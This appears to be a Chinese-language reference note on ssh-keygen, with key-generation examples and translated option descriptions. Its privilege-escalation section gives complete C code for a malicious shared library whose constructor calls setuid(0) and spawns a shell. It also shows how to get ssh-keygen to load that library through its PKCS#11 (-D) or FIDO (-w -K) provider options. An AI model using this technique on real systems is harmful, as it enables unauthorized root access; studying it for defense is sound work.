# ssh-keygen - 认证密钥生成、管理和转换

[官网文档](https://man.openbsd.org/ssh-keygen)

[man7](https://www.man7.org/linux/man-pages/man1/ssh-keygen.1.html)

`ssh-keygen` 为 `ssh(1)` 生成、管理和转换认证密钥。`ssh-keygen` 可以创建供 SSH 协议第 2 版使用的密钥。

要生成的密钥类型通过 `-t` 选项指定。如果调用时不带任何参数，`ssh-keygen` 将生成 Ed25519 密钥。

## 示例


```sh
# 生成一个名为 `key` 的 ssh 密钥，私钥 `key`，公钥 `key.pub`。设置密码为 `''`
ssh-keygen -f key -N ''

# 使用名为 `key` 的私钥登录
ssh -i key 用户名@主机名
```	

### 提权

```sh
# 编译常规提权库
gcc -shared -fPIC -o lib.my.so my_so.c
# -D 导入为 PKCS#11 共享库 ，注意需路径前缀
ssh-keygen -D ./lib.my.so
# 报错
# lib.my.so does not contain expected string C_GetFunctionList
# 额外添加函数 `C_GetFunctionList`，作为提权函数名，或空函数名
```

```sh
# -w 导入为 FIDO 认证器共享库， -K 使用 FIDO 认证器
ssh-keygen -w ./lib.my.so -K
# 报错
# ./lib.my.so does not contain expected string sk_api_version
# 额外添加函数 `sk_api_version`

# Provider "./lib.my.so" implements unsupported version 0x45c50187 (supported: 0x00040000)
# 设置函数 `sk_api_version` 的返回值为版本数字 0x00040000

# Provider ./lib.my.so dlsym(sk_enroll) failed: ./lib.my.so: undefined symbol: sk_enroll
# 添加函数 `sk_enroll`

# Provider "./lib.my.so" dlsym(sk_sign) failed: ./lib.my.so: undefined symbol: sk_sign
# 添加函数 `sk_sign`

# Provider "./lib.my.so" dlsym(sk_load_resident_keys) failed: ./lib.my.so: undefined symbol: sk_load_resident_keys
# 添加函数 `sk_load_resident_keys`

# Provider "./lib.my.so" returned failure -1332501056
# 设置函数 `sk_load_resident_keys` 返回值为 0
```

```c
#include <unistd.h>
#include <stdlib.h>

__attribute__((constructor))
void init(void) {
    setuid(0);
    system("/bin/sh </dev/tty >/dev/tty 2>/dev/tty");
}

long int sk_api_version(void) { 
    return 0x00040000; 
}   
void sk_enroll(void){}
void sk_sign(void){}
int sk_load_resident_keys(void){
    return 0;
}
```

## 选项

选项如下：

- `-f` `filename`  
    指定密钥文件的文件名。

- `-N` `new_passphrase`  
    提供新口令短语。

- `-i`  
    此选项将读取 `-m` 选项指定格式的未加密私钥（或公钥）文件，并将 OpenSSH 兼容的私钥（或公钥）打印到标准输出。此选项允许从其他软件导入密钥，包括若干商业 SSH 实现。默认导入格式为“RFC4716”。

- `-D` `pkcs11`  
    下载 PKCS#11 共享库 `pkcs11` 提供的公钥。与 `-s` 结合使用时，此选项表示 CA 密钥位于 PKCS#11 令牌中（详情请参见“证书”一节）。
    > 需使用拥有前缀的相对或绝对路径

	- `dlopen()`加载指定共享库后会找一个固定导出符号：`C_GetFunctionList`，于是设置的共享库中应当包含此结构（导入头部或设置最小对应结构）

- `-K`  
    从 FIDO 认证器下载驻留密钥。对于每个下载的密钥，公钥和私钥文件将写入当前目录。如果连接了多个 FIDO 认证器，将从第一个被触摸的认证器下载密钥。详情请参见“FIDO 认证器”一节。

- `-w` `provider`  
    指定创建 FIDO 认证器托管的密钥时将使用的库路径，覆盖使用内部 USB HID 支持的默认值。